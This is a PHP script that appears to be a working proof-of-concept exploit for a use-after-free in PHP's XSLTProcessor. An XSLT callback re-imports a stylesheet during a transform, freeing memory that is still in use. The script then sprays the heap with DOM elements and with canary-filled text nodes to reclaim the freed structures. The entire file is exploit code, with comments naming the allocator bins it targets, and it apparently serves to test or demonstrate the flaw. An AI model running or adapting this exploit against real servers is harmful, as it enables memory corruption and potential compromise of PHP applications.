<?php
$canary = hex2bin(getenv('RECLAIM_CANARY'));

$xml = new DOMDocument();
$xml->loadXML('<root><item>a</item><item>b</item><item>c</item></root>');

$xsl = new DOMDocument();
$xsl->loadXML('<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:for-each select="//item">
      <xsl:value-of select="php:function(\'evil\')"/>
    </xsl:for-each>
  </xsl:template>
</xsl:stylesheet>');

$proc = new XSLTProcessor();
$proc->registerPHPFunctions();
$proc->importStylesheet($xsl);
$GLOBALS['proc'] = $proc;
$GLOBALS['_spray'] = [];

$xsl2 = new DOMDocument();
$xsl2->loadXML('<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/">x</xsl:template></xsl:stylesheet>');
$GLOBALS['xsl2'] = $xsl2;

function evil() {
    static $called = false;
    if ($called) return 'z';
    $called = true;

    $canary = hex2bin(getenv('RECLAIM_CANARY'));

    // 1st import: frees old stylesheet at A → tcache[432]=[A]
    $GLOBALS['proc']->importStylesheet($GLOBALS['xsl2']);

    // 2nd import: reclaims A with valid xsltStylesheet (variables=NULL),
    // preventing cleanup crash on the style->variables linked list traversal.
    $xsl3 = new DOMDocument();
    $xsl3->loadXML('<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/">y</xsl:template></xsl:stylesheet>');
    $GLOBALS['proc']->importStylesheet($xsl3);
    $GLOBALS['_spray'][] = $xsl3;

    // Spray 128-byte bin (xmlNode size) with valid XML elements.
    // This reclaims freed XSLT instruction nodes (xsl:value-of, xsl:for-each etc.)
    // with valid xmlNode structs, so the XSLT engine encounters unexpected element
    // types and triggers xsltTransformError → strlen(s) on freed doc URL.
    for ($k = 0; $k < 50; $k++) {
        $xd = new DOMDocument();
        $xd->loadXML('<a><b><c><d><e><f/></e></d></c></b></a>');
        $GLOBALS['_spray'][] = $xd;
    }

    // Spray small strings (32-byte bin) for the freed doc URL with canary
    $content = $canary . str_repeat("\x41", max(0, 6 - strlen($canary)));
    $sd = new DOMDocument();
    for ($i = 0; $i < 5000; $i++) {
        $t = $sd->createTextNode($content);
        $GLOBALS['_spray'][] = $t;
    }
    $GLOBALS['_spray'][] = $sd;

    return 'z';
}

register_shutdown_function(function(){ exit(0); });
error_reporting(0);
@$proc->transformToXml($xml);
exit(0);
